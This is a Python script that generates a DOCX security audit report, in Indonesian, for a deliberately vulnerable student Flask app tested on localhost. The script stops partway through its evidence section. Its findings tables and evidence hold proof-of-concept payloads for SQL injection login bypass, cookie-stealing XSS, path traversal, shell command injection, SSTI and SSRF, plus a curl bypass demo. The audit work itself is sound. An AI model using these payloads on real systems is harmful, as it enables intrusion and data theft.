"""
Generator Laporan Audit Keamanan (Tahap 1) dalam format DOCX.

Data temuan dibaca dari hasil scan nyata:
  docs/audit/sonarqube_issues.json
  docs/audit/sonarqube_measures.json
  docs/audit/zap_summary.json
  docs/audit/bandit.json
  docs/audit/pip_audit.json

Jalankan dari root repo:
  .venv/bin/python docs/generate/generate_report.py
"""

import json
import os
from datetime import date

from docx import Document
from docx.enum.section import WD_SECTION
from docx.enum.table import WD_TABLE_ALIGNMENT
from docx.enum.text import WD_ALIGN_PARAGRAPH, WD_BREAK
from docx.oxml import OxmlElement
from docx.oxml.ns import qn
from docx.shared import Cm, Pt, RGBColor

BASE = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
AUDIT = os.path.join(BASE, "docs", "audit")
OUT = os.path.join(BASE, "docs", "Laporan_Audit_Keamanan_CatatanKu.docx")

# Format wajib laporan: seluruh teks hitam, font Times New Roman.
BLACK = RGBColor(0x00, 0x00, 0x00)
TEXT_FONT = "Times New Roman"

# Warna latar (bukan warna font) untuk penanda severity - dibuat muda agar teks hitam tetap terbaca.
SEV_FILL = {
    "BLOCKER": "F4CCCC",
    "CRITICAL": "F4CCCC",
    "HIGH": "F4CCCC",
    "MEDIUM": "FCE5CD",
    "MAJOR": "FCE5CD",
    "MINOR": "FFF2CC",
    "LOW": "FFF2CC",
    "INFO": "E7E6E6",
    "INFORMATIONAL": "E7E6E6",
    "WARNING": "FCE5CD",
}
SEV_COLOR = {
    "BLOCKER": BLACK,
    "CRITICAL": BLACK,
    "HIGH": BLACK,
    "MEDIUM": BLACK,
    "MAJOR": BLACK,
    "MINOR": BLACK,
    "LOW": BLACK,
    "INFO": BLACK,
    "INFORMATIONAL": BLACK,
}


# ---------------------------------------------------------------------------
# Helper
# ---------------------------------------------------------------------------
def shade(cell, hex_fill):
    tc_pr = cell._tc.get_or_add_tcPr()
    shd = OxmlElement("w:shd")
    shd.set(qn("w:val"), "clear")
    shd.set(qn("w:color"), "auto")
    shd.set(qn("w:fill"), hex_fill)
    tc_pr.append(shd)


def cell_margins(table, top=60, bottom=60, left=90, right=90):
    tbl_pr = table._tbl.tblPr
    mar = OxmlElement("w:tblCellMar")
    for name, value in (("top", top), ("left", left), ("bottom", bottom), ("right", right)):
        node = OxmlElement("w:" + name)
        node.set(qn("w:w"), str(value))
        node.set(qn("w:type"), "dxa")
        mar.append(node)
    tbl_pr.append(mar)


def set_cell(cell, text, bold=False, color=None, size=9, align=None):
    cell.text = ""
    paragraph = cell.paragraphs[0]
    if align:
        paragraph.alignment = align
    run = paragraph.add_run(str(text))
    run.bold = bold
    run.font.size = Pt(size)
    if color:
        run.font.color.rgb = color


def add_table(doc, headers, rows, widths=None, severity_col=None, font_size=9, zebra=True):
    table = doc.add_table(rows=1, cols=len(headers))
    table.style = "Table Grid"
    table.alignment = WD_TABLE_ALIGNMENT.CENTER
    cell_margins(table)
    hdr = table.rows[0].cells
    for i, header in enumerate(headers):
        set_cell(hdr[i], header, bold=True, color=BLACK, size=font_size)
        shade(hdr[i], "D9D9D9")
    for r_idx, row in enumerate(rows):
        cells = table.add_row().cells
        for c_idx, value in enumerate(row):
            text = str(value)
            color = None
            if severity_col is not None and c_idx == severity_col:
                key = text.upper()
                fill = SEV_FILL.get(key)
                if fill:
                    shade(cells[c_idx], fill)
                    color = SEV_COLOR.get(key)
                    set_cell(cells[c_idx], text, bold=True, color=color, size=font_size)
                    continue
            set_cell(cells[c_idx], text, size=font_size)
            if zebra and r_idx % 2 == 1:
                shade(cells[c_idx], "EEF3FA")
    if widths:
        for row in table.rows:
            for i, width in enumerate(widths):
                row.cells[i].width = Cm(width)
    doc.add_paragraph()
    return table


def add_code(doc, code, size=8.5):
    table = doc.add_table(rows=1, cols=1)
    table.style = "Table Grid"
    cell = table.rows[0].cells[0]
    shade(cell, "F3F4F6")
    cell.text = ""
    for line in code.strip("\n").split("\n"):
        paragraph = cell.paragraphs[0] if line == code.strip("\n").split("\n")[0] else cell.add_paragraph()
        run = paragraph.add_run(line)
        run.font.name = "Times New Roman"
        run.font.size = Pt(size)
        paragraph.paragraph_format.space_after = Pt(0)
        paragraph.paragraph_format.line_spacing = 1.0
    doc.add_paragraph()


def para(doc, text, bold=False, italic=False, size=10.5, color=None, align=None, space_after=6):
    p = doc.add_paragraph()
    if align:
        p.alignment = align
    run = p.add_run(text)
    run.bold = bold
    run.italic = italic
    run.font.size = Pt(size)
    if color:
        run.font.color.rgb = color
    p.paragraph_format.space_after = Pt(space_after)
    return p


def rich_para(doc, parts, size=10.5, space_after=6):
    """parts: list of (text, bold, italic)."""
    p = doc.add_paragraph()
    for text, bold, italic in parts:
        run = p.add_run(text)
        run.bold = bold
        run.italic = italic
        run.font.size = Pt(size)
    p.paragraph_format.space_after = Pt(space_after)
    return p


def bullets(doc, items, style="List Bullet"):
    for item in items:
        p = doc.add_paragraph(style=style)
        if isinstance(item, tuple):
            lead, rest = item
            run = p.add_run(lead)
            run.bold = True
            p.add_run(rest)
        else:
            p.add_run(item)
        p.paragraph_format.space_after = Pt(2)


def h1(doc, text):
    heading = doc.add_heading(text, level=1)
    heading.runs[0].font.name = TEXT_FONT
    heading.runs[0].font.color.rgb = BLACK
    heading.runs[0].font.size = Pt(16)
    heading.paragraph_format.space_before = Pt(18)
    heading.paragraph_format.space_after = Pt(8)
    return heading


def h2(doc, text):
    heading = doc.add_heading(text, level=2)
    heading.runs[0].font.name = TEXT_FONT
    heading.runs[0].font.color.rgb = BLACK
    heading.runs[0].font.size = Pt(12.5)
    heading.paragraph_format.space_before = Pt(12)
    heading.paragraph_format.space_after = Pt(5)
    return heading


def h3(doc, text):
    heading = doc.add_heading(text, level=3)
    heading.runs[0].font.name = TEXT_FONT
    heading.runs[0].font.color.rgb = BLACK
    heading.runs[0].font.size = Pt(11)
    heading.paragraph_format.space_before = Pt(9)
    heading.paragraph_format.space_after = Pt(4)
    return heading


def add_page_number(paragraph):
    run = paragraph.add_run()
    run.font.name = TEXT_FONT
    run.font.color.rgb = BLACK
    fld_begin = OxmlElement("w:fldChar")
    fld_begin.set(qn("w:fldCharType"), "begin")
    instr = OxmlElement("w:instrText")
    instr.set(qn("xml:space"), "preserve")
    instr.text = "PAGE"
    fld_end = OxmlElement("w:fldChar")
    fld_end.set(qn("w:fldCharType"), "end")
    run._r.append(fld_begin)
    run._r.append(instr)
    run._r.append(fld_end)


def page_break(doc):
    doc.add_paragraph().add_run().add_break(WD_BREAK.PAGE)


def load(name):
    with open(os.path.join(AUDIT, name), encoding="utf-8") as handle:
        return json.load(handle)


# ---------------------------------------------------------------------------
# Data
# ---------------------------------------------------------------------------
sonar_issues = load("sonarqube_issues.json")["issues"]
sonar_measures = {m["metric"]: m.get("value") for m in load("sonarqube_measures.json")["component"]["measures"]}
zap_alerts = load("zap_summary.json")
bandit = load("bandit.json")["results"]
pip_audit = load("pip_audit.json")

sonar_sev = {"BLOCKER": 0, "CRITICAL": 0, "MAJOR": 0, "MINOR": 0, "INFO": 0}
for issue in sonar_issues:
    sonar_sev[issue["severity"]] = sonar_sev.get(issue["severity"], 0) + 1

zap_risk = {"High": 0, "Medium": 0, "Low": 0, "Informational": 0}
zap_instances = {"High": 0, "Medium": 0, "Low": 0, "Informational": 0}
for alert in zap_alerts:
    zap_risk[alert["risk"]] = zap_risk.get(alert["risk"], 0) + 1
    zap_instances[alert["risk"]] = zap_instances.get(alert["risk"], 0) + alert["count"]

bandit_sev = {"HIGH": 0, "MEDIUM": 0, "LOW": 0}
for issue in bandit:
    bandit_sev[issue["issue_severity"]] += 1

dep_vulns = {}
for dep in pip_audit.get("dependencies", []):
    for vuln in dep.get("vulns", []):
        key = (dep["name"], dep["version"], vuln["id"])
        dep_vulns[key] = vuln.get("fix_versions", [])

# ---------------------------------------------------------------------------
# Dokumen
# ---------------------------------------------------------------------------
doc = Document()

section = doc.sections[0]
section.page_height = Cm(29.7)
section.page_width = Cm(21.0)
section.top_margin = Cm(2.2)
section.bottom_margin = Cm(2.0)
section.left_margin = Cm(2.3)
section.right_margin = Cm(2.3)

style = doc.styles["Normal"]
style.font.name = "Times New Roman"
style.font.size = Pt(12)
style.font.color.rgb = BLACK
style.paragraph_format.line_spacing = 1.15
style.paragraph_format.space_after = Pt(6)

for name in ("List Bullet", "List Number"):
    doc.styles[name].font.name = "Times New Roman"
    doc.styles[name].font.size = Pt(12)

# Footer
footer = section.footer
footer_p = footer.paragraphs[0]
footer_p.alignment = WD_ALIGN_PARAGRAPH.CENTER
run = footer_p.add_run("Laporan Audit Keamanan CatatanKu  |  Hafizh Muhammad Hikmatiar  |  Halaman ")
run.font.name = TEXT_FONT
run.font.size = Pt(8)
run.font.color.rgb = BLACK
add_page_number(footer_p)

# Header
header_p = section.header.paragraphs[0]
header_p.alignment = WD_ALIGN_PARAGRAPH.RIGHT
run = header_p.add_run("Keamanan Aplikasi dan Cloud  -  Universitas Muhammadiyah Cirebon")
run.font.name = TEXT_FONT
run.font.size = Pt(8)
run.font.color.rgb = BLACK

# ===========================================================================
# COVER
# ===========================================================================
para(doc, "LAPORAN AUDIT KEAMANAN APLIKASI WEB", bold=True, size=12, color=BLACK,
     align=WD_ALIGN_PARAGRAPH.CENTER, space_after=24)

doc.add_paragraph()
doc.add_paragraph()

para(doc, "Laporan Audit Keamanan", bold=True, size=30, color=BLACK, align=WD_ALIGN_PARAGRAPH.CENTER, space_after=2)
para(doc, "Aplikasi Web CatatanKu", bold=True, size=30, color=BLACK, align=WD_ALIGN_PARAGRAPH.CENTER, space_after=14)
para(doc, "Vulnerability Assessment dengan OWASP ZAP, SonarQube, Bandit, dan Pengujian Manual",
     italic=True, size=12, color=BLACK, align=WD_ALIGN_PARAGRAPH.CENTER, space_after=4)
para(doc, "Tahap 1 - Keamanan Aplikasi dan Cloud", size=12, color=BLACK, align=WD_ALIGN_PARAGRAPH.CENTER, space_after=40)

info = doc.add_table(rows=4, cols=2)
info.alignment = WD_TABLE_ALIGNMENT.CENTER
info_data = [
    ("Nama", "Hafizh Muhammad Hikmatiar"),
    ("NIM", "230511096"),
    ("Universitas", "Universitas Muhammadiyah Cirebon"),
    ("Mata Kuliah", "Keamanan Aplikasi dan Cloud"),
]
for i, (label, value) in enumerate(info_data):
    set_cell(info.rows[i].cells[0], label, bold=True, size=11)
    set_cell(info.rows[i].cells[1], value, size=11)
    info.rows[i].cells[0].width = Cm(4.2)
    info.rows[i].cells[1].width = Cm(9.5)

doc.add_paragraph()
para(doc, "Disusun pada: " + date.today().strftime("%d %B %Y"), size=10, color=BLACK, align=WD_ALIGN_PARAGRAPH.CENTER)
para(doc, "Target audit: CatatanKu (Flask + SQLite) - lingkungan staging lokal",
     size=10, color=BLACK, align=WD_ALIGN_PARAGRAPH.CENTER)

page_break(doc)

# ===========================================================================
# DAFTAR ISI (manual)
# ===========================================================================
h1(doc, "Daftar Isi")
toc = [
    "Ringkasan Eksekutif",
    "1. Pendahuluan",
    "2. Metodologi",
    "3. Profil Aplikasi",
    "4. Hasil SonarQube (SAST)",
    "5. Hasil OWASP ZAP (DAST)",
    "6. Hasil Bandit (SAST Python)",
    "7. Komponen Pihak Ketiga (SCA)",
    "8. Pengujian Manual dan Bukti Eksploitasi",
    "9. Pemetaan OWASP Top 10:2021",
    "10. Analisis Risiko",
    "11. Rekomendasi Perbaikan",
    "12. Rencana Perbaikan Bertahap",
    "13. Kesimpulan",
    "Lampiran A - Artefak dan Perintah Reproduksi",
]
for item in toc:
    p = doc.add_paragraph()
    r = p.add_run(item)
    r.font.size = Pt(11)
    p.paragraph_format.space_after = Pt(3)
    if not item[0].isdigit():
        r.bold = True

page_break(doc)

# ===========================================================================
# RINGKASAN EKSEKUTIF
# ===========================================================================
h1(doc, "Ringkasan Eksekutif")
para(doc, "Audit keamanan dilakukan terhadap CatatanKu, sebuah aplikasi web catatan dan berbagi file "
          "berbasis Flask dan SQLite yang dijalankan di lingkungan staging lokal. Aplikasi ini sengaja "
          "dibangun dengan banyak kelemahan agar proses audit, pemindaian otomatis, dan perbaikan dapat "
          "didemonstrasikan secara utuh.")
para(doc, "Empat pendekatan dipakai secara bergabung: Static Application Security Testing (SAST) dengan "
          "SonarQube dan Bandit, Dynamic Application Security Testing (DAST) dengan OWASP ZAP, Software "
          "Composition Analysis (SCA) dengan pip-audit, serta pengujian manual terhadap celah yang sulit "
          "ditemukan scanner. Hasilnya, aplikasi tidak layak dipromosikan ke produksi sebelum diperbaiki.")

highlights = [
    ("SonarQube", f"{len(sonar_issues)} vulnerability ({sonar_sev['BLOCKER']} BLOCKER, {sonar_sev['CRITICAL']} CRITICAL, {sonar_sev['MINOR']} MINOR), Security Rating E"),
    ("OWASP ZAP", f"{len(zap_alerts)} jenis alert ({zap_risk['High']} High, {zap_risk['Medium']} Medium, {zap_risk['Low']} Low, {zap_risk['Informational']} Info)"),
    ("Bandit", f"{len(bandit)} temuan ({bandit_sev['HIGH']} High, {bandit_sev['MEDIUM']} Medium, {bandit_sev['LOW']} Low)"),
    ("pip-audit", f"{len(dep_vulns)} advisory unik pada {len({k[0] for k in dep_vulns})} paket"),
    ("Pengujian manual", "10 celah berhasil dieksploitasi (SQLi, IDOR, XSS, path traversal, command injection, SSTI, SSRF, deserialization, dll.)"),
]
add_table(doc, ["Sumber", "Ringkasan Hasil"], highlights, widths=[4.5, 11.5])

h2(doc, "Temuan Paling Kritis")
critical = [
    ["1", "SQL Injection pada halaman login", "Critical", "Bypass autentikasi total dengan payload admin' -- "],
    ["2", "Insecure deserialization (pickle) di /tools/import", "Critical", "Remote Code Execution (RCE) sebagai user aplikasi"],
    ["3", "OS Command Injection di panel admin", "Critical", "Eksekusi perintah shell arbitrer"],
    ["4", "IDOR pada catatan privat", "High", "User biasa membaca catatan privat admin (kredensial staging)"],
    ["5", "Reflected & Stored XSS", "High", "Pencurian cookie sesi / aksi atas nama korban"],
    ["6", "Path Traversal pada download & upload", "High", "Membaca/menulis file di luar direktori yang seharusnya"],
    ["7", "Debug mode + Werkzeug debugger aktif", "High", "Kebocoran stack trace, potensi RCE lewat debugger"],
    ["8", "Kredensial & secret hardcoded", "High", "secret123, admin/admin123 tertanam di source dan data seed"],
]
add_table(doc, ["No", "Temuan", "Severity", "Dampak"], critical, widths=[1.0, 6.0, 2.2, 7.0], severity_col=2)

para(doc, "Kesimpulan singkat: sebelum aplikasi dipakai di staging publik, minimal seluruh temuan "
          "Critical/High harus diperbaiki, autentikasi dan otorisasi dirombak, serta pipeline CI/CD "
          "dipasang sebagai gerbang keamanan otomatis (dibahas pada Tahap 2).", bold=True)

page_break(doc)

# ===========================================================================
# 1. PENDAHULUAN
# ===========================================================================
h1(doc, "1. Pendahuluan")

h2(doc, "1.1 Latar Belakang")
para(doc, "Aplikasi web modern menangani data sensitif dan sering menjadi target serangan otomatis. "
          "Kesalahan kecil seperti penggabungan string ke query SQL, tidak adanya pemeriksaan kepemilikan data, "
          "atau konfigurasi debug yang terbawa ke staging dapat berakibat serius: kebocoran data, pengambilalihan akun, "
          "hingga eksekusi kode pada server.")
para(doc, "CatatanKu dibangun sebagai replika aplikasi staging yang realistis, namun setiap celah ditanam secara "
          "sengaja agar proses audit dapat diukur secara objektif. Audit ini menilai aplikasi dari dua sisi: "
          "kualitas kode sumber (SAST) dan perilaku aplikasi saat berjalan (DAST), lalu memverifikasi temuan secara manual.")

h2(doc, "1.2 Tujuan")
bullets(doc, [
    "Mengidentifikasi kerentanan keamanan pada aplikasi staging CatatanKu.",
    "Mengukur hasil pemindaian OWASP ZAP (DAST) dan SonarQube (SAST) secara terdokumentasi.",
    "Memverifikasi temuan scanner dengan eksploitasi terkontrol (proof of concept).",
    "Memetakan temuan ke OWASP Top 10:2021 dan menilai tingkat risikonya.",
    "Menyusun rekomendasi perbaikan yang dapat ditindaklanjuti secara bertahap.",
])

h2(doc, "1.3 Ruang Lingkup")
bullets(doc, [
    ("Dalam ruang lingkup: ", "kode sumber aplikasi Flask, endpoint HTTP, mekanisme autentikasi/otorisasi, unggah-unduh file, input pengguna, konfigurasi runtime, dan dependensi Python."),
    ("Di luar ruang lingkup: ", "infrastruktur jaringan fisik, sistem operasi host, database produksi, dan data pengguna nyata (aplikasi memakai data contoh)."),
])

h2(doc, "1.4 Batasan")
bullets(doc, [
    "Aplikasi diuji di lingkungan lokal (127.0.0.1) di dalam mesin Bazzite Linux dengan Python 3.15 dan SQLite.",
    "OWASP ZAP dan SonarQube dijalankan dalam mode CLI melalui Podman agar hasil dapat direproduksi.",
    "Pengujian difokuskan pada kerentanan aplikasi, tidak melakukan denial-of-service yang merusak.",
    "Semua eksploitasi dilakukan terhadap aplikasi milik sendiri dengan data dummy.",
])

# ===========================================================================
# 2. METODOLOGI
# ===========================================================================
h1(doc, "2. Metodologi")

h2(doc, "2.1 Pendekatan")
para(doc, "Audit mengikuti alur CIA (Discovery, Identification, Assessment) yang disederhanakan dan mengacu pada "
          "OWASP Testing Guide. Empat lapis pengujian digunakan agar saling menutupi kelemahan masing-masing:")
add_table(
    doc,
    ["Lapis", "Teknik", "Tujuan", "Contoh Temuan"],
    [
        ["SAST", "SonarQube, Bandit", "Menganalisis kode sumber tanpa menjalankan aplikasi", "MD5 untuk password, debug=True, bind 0.0.0.0"],
        ["DAST", "OWASP ZAP (baseline + full scan)", "Menguji aplikasi berjalan dari sisi penyerang", "SQL Injection, XSS, path traversal, SSRF"],
        ["SCA", "pip-audit", "Mengecek komponen pihak ketiga terhadap advisory CVE", "Celah pada Flask dan requests"],
        ["Manual", "curl + analisis kode", "Memverifikasi temuan dan menggali celah logika", "IDOR, command injection, SSTI, deserialization"],
    ],
    widths=[1.8, 4.3, 5.2, 5.2],
)

h2(doc, "2.2 Perangkat dan Lingkungan")
add_table(
    doc,
    ["Perangkat", "Versi / Keterangan", "Peran"],
    [
        ["OWASP ZAP", "image ghcr.io/zaproxy/zaproxy:stable (CLI)", "DAST - baseline & full active scan"],
        ["SonarQube", "26.12.0 Community via Podman", "SAST - kualitas dan keamanan kode"],
        ["SonarScanner CLI", "image sonarsource/sonar-scanner-cli", "Pengirim hasil analisis ke SonarQube"],
        ["Bandit", "1.9.4", "SAST tambahan khusus Python"],
        ["pip-audit", "versi terbaru", "SCA - audit dependensi"],
        ["Podman", "6.2.1", "Runtime container (pengganti Docker)"],
        ["Python", "3.15.2", "Runtime aplikasi"],
        ["Flask + SQLite", "3.0.3 / bawaan Python", "Stack aplikasi target"],
    ],
    widths=[3.8, 6.4, 6.3],
)

h2(doc, "2.3 Prosedur Pengujian")
bullets(doc, [
    ("Persiapan: ", "menjalankan aplikasi staging di 127.0.0.1:5000, mengisi database dengan data contoh (admin, budi, siti)."),
    ("SAST: ", "analisis SonarQube dan Bandit terhadap kode sumber; hasil diambil dari REST API SonarQube."),
    ("DAST: ", "ZAP baseline scan (pasif) dilanjutkan ZAP full scan (spider + active attack) dengan batas 10 menit."),
    ("SCA: ", "pip-audit terhadap requirements.txt untuk mencari advisory keamanan."),
    ("Verifikasi manual: ", "setiap kategori celah diuji dengan payload terkontrol dan bukti HTTP disimpan di docs/audit/evidence/."),
    ("Pelaporan: ", "temuan dinormalisasi, dipetakan ke OWASP Top 10, diberi severity, dan disusun rekomendasi perbaikannya."),
])

# ===========================================================================
# 3. PROFIL APLIKASI
# ===========================================================================
h1(doc, "3. Profil Aplikasi")

h2(doc, "3.1 Deskripsi")
para(doc, "CatatanKu adalah aplikasi web sederhana untuk mencatat hal-hal penting, mengunggah berkas, dan "
          "menyediakan beberapa tools internal (ping, fetch URL, import data). Aplikasi memiliki autentikasi berbasis "
          "session cookie, panel admin, serta API JSON. Seluruh data disimpan di SQLite (app.db).")

h2(doc, "3.2 Fitur")
bullets(doc, [
    "Registrasi dan login pengguna (session-based).",
    "CRUD catatan pribadi dengan fitur pencarian dan catatan privat.",
    "Unggah dan unduh berkas.",
    "Panel admin untuk melihat user, catatan, dan backup direktori.",
    "Tools internal: ping host, fetch URL, sapaan, import pickle/YAML.",
    "API JSON untuk daftar user dan detail catatan.",
    "Reset password dengan token.",
])

h2(doc, "3.3 Teknologi")
add_table(
    doc,
    ["Komponen", "Teknologi"],
    [
        ["Bahasa", "Python 3.15"],
        ["Framework web", "Flask 3.0.3"],
        ["Database", "SQLite 3"],
        ["Template", "Jinja2"],
        ["HTTP client", "requests 2.31.0"],
        ["Server", "Werkzeug development server (debug=True)"],
        ["Container", "Podman (Containerfile berbasis python:3.12-slim)"],
    ],
    widths=[4.5, 11.5],
)

h2(doc, "3.4 Arsitektur Sederhana")
add_code(doc, """
Browser
   |
   v
Flask app (app.py)  -----> SQLite (app.db)
   |  |  |
   |  |  +--> static/uploads/  (berkas pengguna)
   |  +-----> subprocess (ping, tar)
   +--------> requests (fetch URL eksternal)
""")

h2(doc, "3.5 Endpoint Utama")
add_table(
    doc,
    ["Endpoint", "Fungsi", "Catatan Keamanan"],
    [
        ["/login", "Autentikasi", "SQLi, enumerasi user, tanpa rate limit"],
        ["/notes, /note/<id>", "Daftar & detail catatan", "SQLi pencarian, XSS, IDOR"],
        ["/upload, /download", "Unggah/unduh berkas", "Path traversal, upload tanpa validasi"],
        ["/admin", "Panel admin", "Tanpa autentikasi, command injection"],
        ["/tools/*", "Ping, fetch, greet, import", "Command injection, SSRF, SSTI, pickle/YAML"],
        ["/api/users", "API user", "Tanpa autentikasi, membocorkan hash password"],
        ["/forgot, /reset/<user>/<token>", "Reset password", "Token dapat diprediksi (MD5)"],
    ],
    widths=[4.3, 4.5, 7.6],
)

page_break(doc)

# ===========================================================================
# 4. SONARQUBE
# ===========================================================================
h1(doc, "4. Hasil SonarQube (SAST)")
para(doc, "SonarQube menganalisis 345 baris kode (ncloc) pada proyek catatanku. Hasil diambil langsung dari REST API "
          "server SonarQube 26.12.0 setelah proses analisis selesai.")

h2(doc, "4.1 Metrik Kualitas")
add_table(
    doc,
    ["Metrik", "Nilai", "Arti"],
    [
        ["Vulnerabilities", sonar_measures.get("vulnerabilities", "-"), "Jumlah isu keamanan yang dikonfirmasi aturan Sonar"],
        ["Security Rating", f"{sonar_measures.get('security_rating', '-')} (E)", "Peringkat keamanan terendah (A-E)"],
        ["Security Hotspots", sonar_measures.get("security_hotspots", "-"), "Titik sensitif yang perlu review manual"],
        ["Bugs", sonar_measures.get("bugs", "-"), "Defect fungsional"],
        ["Code Smells", sonar_measures.get("code_smells", "-"), "Masalah maintainability"],
        ["Coverage", sonar_measures.get("coverage", "-") + " %", "Tidak ada laporan coverage yang dikirim"],
        ["Duplications", sonar_measures.get("duplicated_lines_density", "-") + " %", "Duplikasi kode"],
        ["Reliability Rating", sonar_measures.get("reliability_rating", "-"), "Skala 1 (A) - 5 (E)"],
    ],
    widths=[4.3, 3.2, 8.5],
)

h2(doc, "4.2 Daftar Temuan")
rows = []
for i, issue in enumerate(sorted(sonar_issues, key=lambda x: ["BLOCKER", "CRITICAL", "MAJOR", "MINOR", "INFO"].index(x["severity"])), 1):
    location = issue["component"].split(":")[-1] + ":" + str(issue.get("line", "-"))
    rows.append([i, issue["severity"], issue["message"], location])
add_table(doc, ["No", "Severity", "Temuan", "Lokasi"], rows, widths=[1.0, 2.2, 9.3, 3.9], severity_col=1)

h2(doc, "4.3 Interpretasi")
bullets(doc, [
    ("BLOCKER - bind 0.0.0.0: ", "aplikasi mendengarkan di semua network interface, sehingga dapat diakses dari jaringan luar tanpa sengaja."),
    ("CRITICAL - hashing MD5: ", "password pengguna dan token reset disimpan dengan MD5 tanpa salt, mudah di-crack dengan rainbow table."),
    ("CRITICAL - tanpa proteksi CSRF: ", "form login, catatan, dan aksi destruktif dapat dipicu dari situs lain."),
    ("MINOR - debug aktif: ", "stack trace dan Werkzeug debugger terbuka bagi pengguna."),
])

page_break(doc)

# ===========================================================================
# 5. ZAP
# ===========================================================================
h1(doc, "5. Hasil OWASP ZAP (DAST)")
para(doc, "Pemindaian dilakukan dalam dua mode: baseline scan (pasif, memeriksa header/konfigurasi) dan full scan "
          "(spider + active scan). ZAP menemukan 24 jenis alert dengan sebaran sebagai berikut.")

h2(doc, "5.1 Ringkasan Risiko")
add_table(
    doc,
    ["Risiko", "Jenis Alert", "Total Instance", "Tindakan"],
    [
        ["High", str(zap_risk["High"]), str(zap_instances["High"]), "Wajib diperbaiki sebelum rilis"],
        ["Medium", str(zap_risk["Medium"]), str(zap_instances["Medium"]), "Perbaiki pada sprint berikutnya"],
        ["Low", str(zap_risk["Low"]), str(zap_instances["Low"]), "Perbaiki bertahap"],
        ["Informational", str(zap_risk["Informational"]), str(zap_instances["Informational"]), "Gunakan sebagai konteks"],
    ],
    widths=[2.8, 3.2, 3.2, 6.8],
    severity_col=0,
)

h2(doc, "5.2 Detail Alert")
zap_order = {"High": 0, "Medium": 1, "Low": 2, "Informational": 3}
rows = []
for i, alert in enumerate(sorted(zap_alerts, key=lambda a: (zap_order.get(a["risk"], 9), -a["count"])), 1):
    rows.append([i, alert["risk"], alert["name"], alert["count"], "CWE-" + str(alert["cweid"])])
add_table(doc, ["No", "Risiko", "Nama Alert", "Instance", "CWE"], rows, widths=[1.0, 2.2, 9.0, 1.8, 2.4], severity_col=1, font_size=8.5)

h2(doc, "5.3 Temuan High yang Terkonfirmasi")
add_table(
    doc,
    ["Alert", "Endpoint Terdampak", "Penjelasan"],
    [
        ["SQL Injection", "/login", "Payload ZAP mengubah query login hingga error SQL / bypass"],
        ["Cross Site Scripting (Reflected)", "/tools/greet, /tools/yaml", "Input dipantulkan tanpa encoding"],
        ["Path Traversal", "/download?file=/etc/passwd", "File di luar direktori upload dapat dibaca"],
        ["Remote File Inclusion (SSRF)", "/tools/fetch?url=...", "Server mengambil URL yang dikendalikan penyerang"],
    ],
    widths=[4.5, 4.7, 7.2],
)

page_break(doc)

# ===========================================================================
# 6. BANDIT
# ===========================================================================
h1(doc, "6. Hasil Bandit (SAST Python)")
para(doc, "Bandit memindai 330 baris kode Python dan menemukan "
          f"{len(bandit)} isu: {bandit_sev['HIGH']} High, {bandit_sev['MEDIUM']} Medium, {bandit_sev['LOW']} Low.")
rows = []
for i, issue in enumerate(sorted(bandit, key=lambda x: ["HIGH", "MEDIUM", "LOW"].index(x["issue_severity"])), 1):
    rows.append([
        i, issue["issue_severity"], issue["test_id"] + " " + issue["test_name"],
        issue["filename"].replace("./", "") + ":" + str(issue["line_number"]), issue["issue_text"][:90],
    ])
add_table(doc, ["No", "Severity", "Rule", "Lokasi", "Deskripsi"], rows, widths=[1.0, 2.0, 4.2, 2.9, 6.3], severity_col=1, font_size=8.5)

h2(doc, "6.1 Catatan")
bullets(doc, [
    "B602 (shell=True) muncul dua kali: pada /admin (backup) dan /tools/ping - keduanya berujung command injection.",
    "B301 (pickle) dan B506 (yaml.load) adalah jalur menuju RCE melalui data yang tidak tepercaya.",
    "B324 (MD5) muncul tiga kali di app.py dan sekali di seed.py.",
    "B201 (flask_debug_true) menandakan debugger interaktif aktif di runtime.",
])

page_break(doc)

# ===========================================================================
# 7. SCA
# ===========================================================================
h1(doc, "7. Komponen Pihak Ketiga (SCA)")
para(doc, "pip-audit memeriksa requirements.txt terhadap database advisory keamanan. Ditemukan "
          f"{len(dep_vulns)} advisory unik pada {len({k[0] for k in dep_vulns})} paket:")
rows = []
for (name, version, vuln_id), fixes in dep_vulns.items():
    rows.append([name, version, vuln_id, ", ".join(fixes) if fixes else "belum tersedia"])
add_table(doc, ["Paket", "Versi Terpasang", "Advisory", "Versi Perbaikan"], rows, widths=[3.0, 3.0, 4.8, 5.6])

para(doc, "Rekomendasi: naikkan dependensi ke versi perbaikan, kunci versi (lockfile), aktifkan Dependabot/Renovate, "
          "dan jalankan pip-audit pada setiap pull request (lihat pipeline Tahap 2).")

# ===========================================================================
# 8. MANUAL
# ===========================================================================
h1(doc, "8. Pengujian Manual dan Bukti Eksploitasi")
para(doc, "Scanner tidak selalu dapat menembus alur yang butuh sesi atau logika bisnis. Karena itu, temuan diverifikasi "
          "manual. Seluruh bukti tersimpan di docs/audit/evidence/.")
manual = [
    ["1", "SQL Injection login bypass", "Critical", "admin' -- ", "Login sebagai admin tanpa password"],
    ["2", "IDOR catatan privat", "High", "GET /note/1 sebagai budi", "Kredensial staging admin terbaca"],
    ["3", "Reflected XSS", "High", "<script>alert(document.cookie)</script> di q", "JavaScript dieksekusi di browser korban"],
    ["4", "Path Traversal (download)", "High", "file=../../requirements.txt", "Membaca file di luar folder upload"],
    ["5", "OS Command Injection", "Critical", "dir=static;id", "Perintah shell dieksekusi server"],
    ["6", "SSTI", "Critical", "name={{7*7}}", "Template dievaluasi (berpotensi RCE)"],
    ["7", "SSRF", "High", "url=http://127.0.0.1:5000/api/users", "Server mengakses layanan internal"],
    ["8", "Insecure Deserialization", "Critical", "pickle payload base64", "RCE - id dieksekusi server"],
    ["9", "Exposure API user", "High", "GET /api/users", "Hash password semua user terbaca"],
    ["10", "Unauthenticated admin", "Critical", "GET /admin", "Panel admin terbuka tanpa login"],
]
add_table(doc, ["No", "Kerentanan", "Severity", "Payload / Aksi", "Dampak"], manual, widths=[1.0, 4.0, 2.0, 4.6, 4.8], severity_col=2)

h2(doc, "8.1 Contoh Bukti")
h3(doc, "SQL Injection - bypass autentikasi")
add_code(doc, """
$ curl -c c.txt -o /dev/null -w "%{http_code} -> %{redirect_url}" \\
    -d "username=admin' -- &password=x" http://127.0.0.1:5000/login
302 -> http://127.0.0.1:5000/notes
""")
para(doc, "Query yang terbentuk: SELECT * FROM users WHERE username = 'admin' -- ' AND password = '...'. "
          "Bagian setelah -- menjadi komentar sehingga pengecekan password diabaikan.", size=9.5)

h3(doc, "Insecure Deserialization - eksekusi kode")
add_code(doc, """
